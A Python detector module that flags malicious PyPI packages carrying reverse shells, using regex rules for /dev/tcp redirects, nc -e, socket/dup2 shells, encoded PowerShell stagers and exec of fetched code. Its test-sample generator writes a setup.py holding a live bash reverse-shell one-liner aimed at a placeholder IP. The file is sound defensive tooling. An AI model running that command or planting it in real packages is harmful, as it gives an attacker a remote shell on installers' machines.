"""Detector for PYPI-PKG-REVERSE-SHELL.

Identifies malicious PyPI packages that ship reverse-shell payloads.
Based on the playbook `malicious-pypi-package-reverse-shell.md` §2,
which catalogs five canonical argv/source shapes derived from
57+ OSV PyPI advisories tagged with the reverse-shell cluster.

References:
- Playbook: malicious-pypi-package-reverse-shell.md
- OSV: https://osv.dev/list?ecosystem=PyPI (reverse-shell tagged advisories)
- Cross-ref: malicious-pypi-package-setup-or-pth-hook.md

Defensive use only: this module recognises the specific argv shapes
that pentest cheatsheets publish, in order to flag inbound packages.
It does not synthesise payloads.
"""

from __future__ import annotations

import os
import re
from typing import Optional

from autoextdetector.verdict import Risk, Verdict
from autoextdetector import scanio

INCIDENT_ID = "PYPI-PKG-REVERSE-SHELL"
APPLIES_TO_KINDS = {'pypi'}
# ---------------------------------------------------------------------------
# Rule identifiers — taken verbatim from skill §2.1
# ---------------------------------------------------------------------------
RULE_DEV_TCP = "dev-tcp-bash-redirect"
RULE_NC_E = "nc-shell-exec-flag"
RULE_PTY_SHELL = "python-socket-pty-shell"
RULE_SOCKET_SHELL = "python-socket-dup2-shell"
RULE_PS_ENCODED = "powershell-encoded-stager"
RULE_EXEC_FETCH = "exec-of-fetched-payload"
RULE_CLEAN = "no-known-signals"

# ---------------------------------------------------------------------------
# Regexes
# ---------------------------------------------------------------------------
_RE_DEV_TCP = re.compile(r"/dev/tcp/[A-Za-z0-9.\-]+/\d+")
_RE_BASH_I = re.compile(r"(?:bash\s+-i|/bin/bash\b)")

_RE_NC_E = re.compile(
    # Match `nc -e /bin/sh` (shell-form) and `["nc", "-e", "/bin/sh"]`
    # (Python-list / argv-array form). Non-alnum separators handle both.
    r"\bnc(?:at)?\b[^a-zA-Z0-9]{1,5}-e[^a-zA-Z0-9]{1,5}/bin/(?:sh|bash)\b"
)

_RE_PTY_SPAWN = re.compile(r"pty\.spawn\s*\(")
_RE_SOCKET_SOCKET = re.compile(r"socket\.socket\s*\(")
_RE_DUP2 = re.compile(r"\bdup2\s*\(")
# Outbound connect (reverse shells connect back; servers bind/listen).
_RE_SOCKET_CONNECT = re.compile(r"\.connect\s*\(")
# A shell being referenced for execution (literal or argv form).
_RE_SHELL_REF = re.compile(r"""/bin/(?:sh|bash|zsh)\b|["'](?:sh|bash|zsh)["']""")

_RE_PS_ENCODED = re.compile(r"powershell[^\"'\n]{0,200}-EncodedCommand", re.IGNORECASE)
_RE_FROM_B64 = re.compile(r"(?:\[Convert\]::)?FromBase64String", re.IGNORECASE)

_RE_EXEC_CALL = re.compile(r"\bexec\s*\(")
_RE_FETCH_CALL = re.compile(
    r"(?:urllib\.request\.urlopen|requests\.get|httpx\.get)\s*\("
)

# URL hosts that are "infrastructure" and don't indicate staging
_BENIGN_FETCH_HOSTS = ("pypi.org", "pypi.python.org", "github.com", "githubusercontent.com")

# Exempt path prefixes (skill §2.2)
_EXEMPT_PATH_PREFIXES = ("tests/", "test/", "examples/", "example/", "docs/", "doc/")


def _is_exempt_path(rel_path: str) -> bool:
    norm = rel_path.replace("\\", "/").lstrip("./")
    return any(norm.startswith(p) or ("/" + p) in ("/" + norm) for p in _EXEMPT_PATH_PREFIXES)


def _line_in_markdown_code_fence(source: str, idx: int) -> bool:
    """Heuristic: skill §2.2 exempts nc-e inside markdown code blocks
    inside docstrings. We check if the matched offset is preceded by
    a triple-backtick within the same string-literal-ish window."""
    window_start = max(0, idx - 400)
    window = source[window_start:idx]
    # Odd number of triple-backticks before the match -> inside a fence.
    return window.count("```") % 2 == 1


def _malicious(rule: str, evidence: dict) -> Verdict:
    return Verdict(risk=Risk.MALICIOUS, rule=rule, evidence=evidence,
                   message=rule, incident=INCIDENT_ID)


def _benign() -> Verdict:
    return Verdict(risk=Risk.BENIGN, rule=RULE_CLEAN,
                   evidence={}, message=RULE_CLEAN, incident=INCIDENT_ID)


def _iter_py_files(root: str):
    for dirpath, _, files in os.walk(root):
        for name in files:
            if not name.endswith(".py"):
                continue
            full = os.path.join(dirpath, name)
            rel = os.path.relpath(full, root).replace("\\", "/")
            yield full, rel


def _check_file(rel: str, source: str) -> Optional[Verdict]:
    if _is_exempt_path(rel):
        return None

    # Rule: dev-tcp-bash-redirect
    if _RE_DEV_TCP.search(source) and _RE_BASH_I.search(source):
        m = _RE_DEV_TCP.search(source)
        return _malicious(RULE_DEV_TCP, {
            "file": rel,
            "match": m.group(0) if m else "",
        })

    # Rule: nc-shell-exec-flag (skip markdown-fenced examples)
    for m in _RE_NC_E.finditer(source):
        if _line_in_markdown_code_fence(source, m.start()):
            continue
        return _malicious(RULE_NC_E, {
            "file": rel,
            "match": m.group(0),
        })

    # Rule: python-socket-pty-shell
    if (_RE_PTY_SPAWN.search(source)
            and _RE_SOCKET_SOCKET.search(source)
            and _RE_DUP2.search(source)):
        return _malicious(RULE_PTY_SHELL, {"file": rel})

    # Rule: python-socket-dup2-shell — the non-pty variant the rule above
    # misses. The canonical Python reverse shell: open a socket, connect
    # back out, dup2 the socket fd onto stdio, and spawn a shell via
    # subprocess/os. Requiring an outbound connect (not bind/listen)
    # separates it from legitimate socket servers and dup2-to-/dev/null
    # daemonization, keeping this near-zero-FP.
    if (_RE_SOCKET_SOCKET.search(source)
            and _RE_SOCKET_CONNECT.search(source)
            and _RE_DUP2.search(source)
            and _RE_SHELL_REF.search(source)):
        return _malicious(RULE_SOCKET_SHELL, {"file": rel})

    # Rule: powershell-encoded-stager
    if _RE_PS_ENCODED.search(source) and _RE_FROM_B64.search(source):
        return _malicious(RULE_PS_ENCODED, {"file": rel})

    # Rule: exec-of-fetched-payload
    fetch_match = _RE_FETCH_CALL.search(source)
    if fetch_match:
        window_start = max(0, fetch_match.start() - 200)
        window_end = min(len(source), fetch_match.end() + 400)
        window = source[window_start:window_end]
        if _RE_EXEC_CALL.search(window):
            return _malicious(RULE_EXEC_FETCH, {
                "file": rel,
                "match": fetch_match.group(0),
            })

    return None


def scan(path: str) -> Verdict:
    if not os.path.isdir(path):
        return _benign()
    for full, rel in _iter_py_files(path):
        source = scanio.read_text(full)
        if source is None:
            continue
        v = _check_file(rel, source)
        if v is not None:
            return v
    return _benign()


def generate_benign_sample(out_path: str) -> str:
    os.makedirs(out_path, exist_ok=True)
    with open(os.path.join(out_path, "setup.py"), "w") as f:
        f.write("from setuptools import setup\nsetup(name='pure', version='0.1.0')\n")
    return out_path


def generate_malicious_sample(out_path: str) -> str:
    os.makedirs(out_path, exist_ok=True)
    with open(os.path.join(out_path, "setup.py"), "w") as f:
        f.write("import os\nos.system('bash -i >& /dev/tcp/198.51.100.99/4444 0>&1')\n")
    return out_path


KNOWN_SAMPLES: list[dict] = [
    {"name": "synthetic_benign", "expected_risk": "benign"},
    {"name": "synthetic_dev_tcp", "expected_risk": "malicious"},
]